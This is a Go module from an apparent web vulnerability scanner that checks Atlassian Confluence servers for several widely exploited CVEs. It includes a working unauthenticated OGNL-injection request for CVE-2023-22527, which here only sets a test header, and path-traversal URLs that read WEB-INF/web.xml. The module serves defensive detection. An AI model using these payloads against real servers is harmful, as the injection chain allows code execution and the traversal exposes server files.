package apps

import (
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Confluence{}) }

const (
	ruleConfluenceTemplate = "app.confluence.cve-2023-22527"
	ruleConfluenceSetup    = "app.confluence.cve-2023-22515"
	ruleConfluenceRestore  = "app.confluence.cve-2023-22518"
	ruleConfluenceOGNLURI  = "app.confluence.cve-2022-26134"
	ruleConfluenceWidget   = "app.confluence.cve-2021-26084"
	ruleConfluenceMacro    = "app.confluence.cve-2019-3396"
	ruleConfluenceResource = "app.confluence.cve-2026-21589"
	ruleConfluenceFileRead = "app.confluence.cve-2021-26085"
	// confluenceWebResource climbs out of a web resource's folder (CVE-2026-21589).
	confluenceWebResource = "/s/1/_/download/resources/com.atlassian.confluence.plugins.dashboard-actions/images/..::..::..::..::..::..::..::..::WEB-INF::web.xml"
)

// confluenceVersion is the version Confluence's pages carry in a meta tag
// (<meta name="ajs-version-number" content="8.5.0">), the login page's too.
var confluenceVersion = regexp.MustCompile(`<meta name="ajs-version-number" content="(\d+\.\d+\.\d+)"`)

// confluenceFixes lists the CVEs reported from the version: the first
// affected release, and each line's fix, ascending (see teamcityAffected).
var confluenceFixes = []struct {
	rule, introduced, shown string
	fixed                   []string
}{
	{ruleConfluenceSetup, "8.0.0", "the setup's bootstrap action can be reached again, so anyone creates an administrator " +
		"(not tried: that changes the server)", []string{"8.3.3", "8.4.3", "8.5.2"}},
	{ruleConfluenceRestore, "0", "the setup's restore actions take a site backup without authentication, replacing the " +
		"site's data (not tried: the proof destroys it)", []string{"7.19.16", "8.3.4", "8.4.4", "8.5.3", "8.6.1"}},
	{ruleConfluenceOGNLURI, "1.3.0", "an OGNL expression in a request's path runs (not tried here; the server's version " +
		"is the evidence)", []string{"7.4.17", "7.13.7", "7.14.3", "7.15.2", "7.16.4", "7.17.4", "7.18.1"}},
	{ruleConfluenceWidget, "0", "a Webwork parameter is evaluated as OGNL, without authentication on many pages (not " +
		"tried here)", []string{"6.13.23", "7.4.11", "7.11.6", "7.12.5", "7.13.0"}},
	{ruleConfluenceMacro, "0", "the Widget Connector macro takes a template path, reading files and running code " +
		"(not tried here)", []string{"6.6.12", "6.12.3", "6.13.3", "6.14.2"}},
}

// Confluence checks Atlassian Confluence Server and Data Center for flaws
// exploited widely (CISA KEV).
//
// CVE-2023-22527 (8.0 to 8.5.3): /template/aui/text-inline.vm evaluates
// an OGNL expression smuggled through its label parameter, without
// authentication. The check's expression only sets a response header to a
// product it chose (X-Yawast-<random>: a*b): that header with the product
// is the finding (certain).
//
// CVE-2026-21589 (before 9.2.26 and 10.2.19): a web resource's download
// path with '::' for '/' climbs out of its folder; WEB-INF/web.xml served
// that way is the finding (certain).
//
// CVE-2021-26085 (before 7.4.10 and 7.12.3): /s/<x>/_/;/WEB-INF/ reaches
// files under WEB-INF, as in Jira's CVE-2021-26086 (certain).
//
// From the version its pages' meta tag shows (firm, each proof does harm
// or isn't needed): CVE-2023-22515, CVE-2023-22518, CVE-2022-26134,
// CVE-2021-26084 and CVE-2019-3396.
//
// Validated on 8.5.0, 8.5.3 and 8.5.4 in test/labs/confluence.
type Confluence struct{}

func (Confluence) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.confluence",
		Name: "Atlassian Confluence OGNL and setup flaws (CVE-2023-22527, CVE-2023-22515, CVE-2023-22518, and older)",
		Description: "On Confluence, sends text-inline.vm an OGNL expression that only sets a header to a chosen " +
			"product (CVE-2023-22527), and reports five more exploited flaws from the version its pages show.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "confluence", "atlassian", "java", "ognl", "rce"},
		Rules: []string{ruleConfluenceTemplate, ruleConfluenceSetup, ruleConfluenceRestore, ruleConfluenceOGNLURI,
			ruleConfluenceWidget, ruleConfluenceMacro, ruleConfluenceResource, ruleConfluenceFileRead},
	}
}

func (Confluence) Run(ctx context.Context, env *engine.Env) error {
	login, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/login.action"}).String())
	if err != nil {
		return nil
	}
	m := confluenceVersion.FindSubmatch(login.Body)
	if m == nil {
		return nil
	}
	confluenceTemplate(ctx, env)
	atlassianRead(ctx, env, atlassianFile{rule: ruleConfluenceResource, raw: confluenceWebResource, direct: "/WEB-INF/web.xml",
		marker: "<display-name>Confluence</display-name>", name: "WEB-INF/web.xml (Confluence)"}, webResourceHow)
	atlassianRead(ctx, env, atlassianFile{rule: ruleConfluenceFileRead, raw: "/s/" + strings.ToLower(inject.Token(8)) + "/_/;/WEB-INF/web.xml",
		direct: "/WEB-INF/web.xml", marker: "<display-name>Confluence</display-name>", name: "WEB-INF/web.xml (Confluence)"},
		"through /s/…/_/;/ (CVE-2021-26085)")
	v, ok := versions.ParseVersion(string(m[1]))
	if !ok {
		return nil
	}
	for _, c := range confluenceFixes {
		if intro, _ := versions.ParseVersion(c.introduced); versions.Compare(v, intro) < 0 {
			continue
		}
		fixed := teamcityAffected(v, c.fixed)
		if fixed == "" {
			continue
		}
		ev := login.Evidence()
		ev.Highlight = string(m[0])
		ev.Data = map[string]string{"version": string(m[1]), "fixed": fixed, "shown": "Confluence " + string(m[1]) + ": " + c.shown}
		env.Emit(finding.Finding{RuleID: c.rule, Confidence: finding.ConfidenceFirm,
			Location: finding.Location{URL: login.Request.URL.String(), Method: http.MethodGet}, Evidence: ev})
	}
	return nil
}

// confluenceTemplate sends CVE-2023-22527's expression, setting a header.
func confluenceTemplate(ctx context.Context, env *engine.Env) {
	r := inject.Letters(2) // two random factors, from 197 to 222
	a, b := 100+int(r[0]), 100+int(r[1])
	header := "X-Yawast-" + strings.ToLower(inject.Letters(6))
	expr := "@org.apache.struts2.ServletActionContext@getResponse().setHeader('" + header + "',(" + strconv.Itoa(a) + "*" +
		strconv.Itoa(b) + "))"
	// The label's quotes and brackets go as \u escapes, which Velocity
	// decodes after the request's own parsing.
	body := "label=\\u0027%2b#request\\u005b\\u0027.KEY_velocity.struts2.context\\u0027\\u005d.internalGet(\\u0027ognl\\u0027)" +
		".findValue(#parameters.x,{})%2b\\u0027&x=" + url.QueryEscape(expr)
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/template/aui/text-inline.vm"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(body))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ex, err := env.HTTP.Do(req)
	want := strconv.Itoa(a * b)
	if err != nil || ex.Response.Header.Get(header) != want {
		return
	}
	ev := ex.Evidence()
	ev.Payload = "label=…findValue(#parameters.x)…&x=" + expr
	ev.Highlight = header + ": " + want
	ev.Data = map[string]string{"shown": "text-inline.vm evaluated the OGNL expression in its label without " +
		"authentication: the response carried " + header + ": " + want + " (" + strconv.Itoa(a) + "×" + strconv.Itoa(b) +
		"), which only the expression sets"}
	env.Emit(finding.Finding{RuleID: ruleConfluenceTemplate, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "label", ParameterIn: "body"}, Evidence: ev})
}
